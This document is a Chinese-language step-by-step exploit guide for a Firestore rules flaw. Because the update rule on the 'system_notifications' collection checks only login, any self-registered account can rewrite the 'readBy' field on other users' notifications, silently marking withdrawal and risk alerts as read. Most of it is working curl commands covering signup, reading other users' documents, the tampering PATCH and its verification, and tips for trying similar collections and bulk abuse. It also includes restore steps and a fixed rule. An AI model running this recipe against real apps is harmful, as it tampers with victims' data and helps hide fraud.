# Firestore system_notifications update 规则不校验归属
## —— 任意登录用户可改写他人通知的 readBy（静默把受害者的资金/风控提醒标记为已读）

## 0. 一句话结论

`system_notifications` 集合的 **update 规则只校验「请求已登录」**，既没有
`request.auth.uid == resource.data.targetUserId` 的资源级归属校验，也没有
`request.resource.data.diff(resource.data).affectedKeys().hasOnly(['readBy'])` 的字段白名单。
结果是：**任意自助注册的普通账号（role=client）可以 PATCH 任何人的通知文档，改 `readBy` 字段，
HTTP 200 且真实落库**。受害者的「提现被拒 / 入金到账 / 提现密码被修改」等通知会在客户端被当作已读，
未读红点/弹层不再出现。

同一文档改 message / targetUserId / active / title / type / createdAt → 403；
create → 403；匿名 PATCH → 403。所以这是一个**只漏了一个字段**的 update 规则，影响面是
跨用户完整性破坏（通知读状态篡改），不是改写通知内容，也不涉及账号接管或出款。

> 关系说明：读侧同根因的 list 全量泄露见条目
> `firestore-rules-login-only-system-notifications-cross-user-r`（id 674）。
> 那条里写的「该集合带普通 token 的 POST/PATCH/DELETE 一律 403」**已被本条实测推翻**：
> 只需 `updateMask.fieldPaths=readBy`，PATCH 就是 200。两条应一起看。

## 1. 前置条件

- 目标 Firebase 项目开放自助注册（或存在任意可登录的低权限账号）；
- 从目标公开前端取得 `projectId` 与 web `apiKey`：
  - `GET https://<target>/__/firebase/init.json`
  - 或主 bundle / `__/firebase/init.js` / `firebase-messaging-sw.js` 里的 `firebaseConfig`
- 需要目标集合中**某个他人的文档 ID**：
  - 若读侧也存在越权（常见），直接 `GET .../documents/system_notifications?pageSize=100` 拿 docId；
  - 或从客户端 bundle、缓存、泄露的导出文件里取；
- `idToken` 有效期 1 小时（`expiresIn=3600`），过期重登。

## 2. 建立请求骨架

```bash
KEY='<FIREBASE_WEB_API_KEY>'
PID='<PROJECT_ID>'
IDT='<自己的 idToken>'
UID='<自己的 uid / localId>'
DOC='<他人的 system_notifications 文档 ID>'
BASE="https://firestore.googleapis.com/v1/projects/$PID/databases/(default)/documents/system_notifications"
```

拿 idToken（自助注册）：

```bash
curl -sS "https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=$KEY" \
  -H 'Content-Type: application/json' \
  -d '{"email":"probe.<rand>@example.com","password":"<强口令>","returnSecureToken":true}'
# 回包取 localId / idToken
```

## 3. 读一次原值（留证 + 之后要还原）

```bash
curl -sS -H "Authorization: Bearer $IDT" "$BASE/$DOC?key=$KEY" -o before.json
python3 -c 'import json;d=json.load(open("before.json"));print(d["fields"].get("readBy"), d["fields"].get("targetUserId"))'
```

记录 `readBy` 的原始值（可能是空数组，也可能是别人的 uid 列表），以及 `targetUserId`
以证明这不是自己的通知。

## 4. 核心一步：PATCH 他人文档的 readBy

```bash
curl -sS -o patch.json -w '%{http_code}\n' \
  -X PATCH "$BASE/$DOC?key=$KEY&updateMask.fieldPaths=readBy" \
  -H "Authorization: Bearer $IDT" \
  -H 'Content-Type: application/json' \
  -d "{\"fields\":{\"readBy\":{\"arrayValue\":{\"values\":[{\"stringValue\":\"$UID\"}]}}}}"
```

命中回显（HTTP 200，回包即更新后的文档）：

```json
{"name":"projects/<PID>/databases/(default)/documents/system_notifications/<DOC>",
 "fields":{"targetUserId":{"stringValue":"<他人邮箱/uid>"},
           "title":{"stringValue":"❌ Withdrawal Rejected"},
           "readBy":{"arrayValue":{"values":[{"stringValue":"<自己的 uid>"}]}}}}
```

清空读回执（让通知重新变「未读」，或制造相反干扰）同样可用：

```bash
-d '{"fields":{"readBy":{"arrayValue":{}}}}'
```

## 5. 判据：必须回读确认落库

HTTP 200 只是规则放行，还要证明数据真的变了：

```bash
curl -sS -H "Authorization: Bearer $IDT" "$BASE/$DOC?key=$KEY" | \
  python3 -c 'import sys,json;d=json.load(sys.stdin);print(d["fields"].get("readBy"))'
# 期望：[{'stringValue': '<自己的 uid>'}]
```

四条判据：

1. PATCH 返回 **200**，不是 403；
2. 紧接 GET 同一文档，`readBy` **已包含自己的 uid**（与 before 不同）；
3. 第二个互不相关的普通账号 B 对**同一他人文档**重复 PATCH 也 **200** → 排除「只有自己能改自己」；
4. 对照项全部 403（见第 6 节）→ 排除「整张集合规则失守」，把影响精确限定在 readBy。

## 6. 反向/对照（别省，决定报告怎么写）

```bash
# 6.1 改正文 → 期望 403
curl -sS -o /dev/null -w '%{http_code}\n' -X PATCH \
  "$BASE/$DOC?key=$KEY&updateMask.fieldPaths=message" \
  -H "Authorization: Bearer $IDT" -H 'Content-Type: application/json' \
  -d '{"fields":{"message":{"stringValue":"tampered"}}}'

# 6.2 依次换 targetUserId / active / title / type / createdAt 重复，期望均 403
# 6.3 创建通知 → 期望 403
curl -sS -o /dev/null -w '%{http_code}\n' -X POST \
  "$BASE?key=$KEY" -H "Authorization: Bearer $IDT" -H 'Content-Type: application/json' \
  -d '{"fields":{"targetUserId":{"stringValue":"<uid>"},"title":{"stringValue":"x"}}}'

# 6.4 匿名改 readBy → 期望 403
curl -sS -o /dev/null -w '%{http_code}\n' -X PATCH \
  "$BASE/$DOC?key=$KEY&updateMask.fieldPaths=readBy" -H 'Content-Type: application/json' \
  -d '{"fields":{"readBy":{"arrayValue":{"values":[{"stringValue":"x"}]}}}}'
```

403 错误体：

```json
{"error":{"code":403,"message":"Missing or insufficient permissions.","status":"PERMISSION_DENIED"}}
```

要点：**改 message 必须用真实新值**。若发的值与现值相同，Firestore 可能不触发规则差异判断，
容易得到「200 其实没改」的假象；用明显不同的值做对照才干净。

## 7. 收尾：还原

```bash
# 把 readBy 改回 before.json 里的原值（原样构造 arrayValue），再 GET 确认
curl -sS -o /dev/null -w '%{http_code}\n' -X PATCH \
  "$BASE/$DOC?key=$KEY&updateMask.fieldPaths=readBy" \
  -H "Authorization: Bearer $IDT" -H 'Content-Type: application/json' \
  -d '<before 中的 readBy 原值>'
```

报告里要写清「已还原、还原后 GET 确认回原值」，否则等于留了生产数据污染。

## 8. 失败时常见原因

- **403 即使只改 readBy**：规则确实做了归属校验或字段白名单 → 本路线不通，记 negative；
  可换 `notifications` / `alerts` / `messages` 等同类集合逐个试（规则常只给主集合加固）。
- **400 `API key not valid`**：KEY 取错（messagingSenderId、旧 key）；从 `/__/firebase/init.json` 的 `apiKey` 重新取。
- **404 `NOT_FOUND`**：docId 错、集合名错，或数据库不是 `(default)`（多库项目换 database id）。
- **403 但读侧能 list**：说明读写规则不同，读侧缺陷不能直接推写侧，必须单独实测。
- **200 但 GET 后字段没变**：`updateMask.fieldPaths` 拼错（要 camelCase、与文档字段名完全一致）；
  或请求被本机代理改写（加 `--noproxy '*'` 复测）。
- **401 / idToken 过期**：重新 `signInWithPassword`。
- **PATCH 用了 `?key=` 却没带 Authorization**：匿名 403，别误判成规则已修。

## 9. 影响面（写报告用）

- 把任意受害者的资金/风控通知标记为已读：`❌ Withdrawal Rejected`、`✅ Deposit Approved`、
  提现密码修改、风控警告等，客户端的未读提醒/弹层消失；
- 可批量操作（先 list 拿全站 docId，再逐个 PATCH），也可能清空 readBy 制造反向干扰；
- 与社工/钓鱼配合可显著降低受害者警觉（「没看到提现被拒，以为在正常处理中」）；
- 边界：不能改正文、不能改 targetUserId（不能把通知改派给自己/他人）、不能造新通知，
  通知里也不含凭据，因此**未升级为账号接管或资金出款**；严重度按跨用户完整性破坏定 medium。

## 10. 修复建议

```javascript
match /system_notifications/{docId} {
  allow read: if request.auth != null
              && resource.data.targetUserId == request.auth.uid;
  allow list: if request.auth != null
              && resource.data.targetUserId == request.auth.uid;
  allow update: if request.auth != null
              && request.auth.uid == resource.data.targetUserId
              && request.resource.data.diff(resource.data)
                   .affectedKeys().hasOnly(['readBy'])
              && request.resource.data.readBy is list;
  allow create, delete: if false;   // 一律走 Cloud Functions / Admin SDK
}
```

注意：
- `list` 与 `get` 要分别写，只写 `get` 时 `list` 可能仍被放行；
- 只加字段白名单不加归属校验仍可改他人读状态；两者必须同时存在；
- `targetUserId` 在本项目里混用了 uid 与邮箱两种主键，规则要按实际存储类型归一（或统一改成 uid）；
- 更稳的做法：读状态收进 Cloud Functions，客户端不直连该集合。

## 11. 测试纪律

- 先 GET 存原值，改完**必须还原**并回读确认；
- 只针对 1~2 个文档做证明，不要批量刷全站；
- 落盘/汇报前把邮箱、uid、apiKey 全部脱敏为 `<REDACTED>`，正文与截图都不留原值。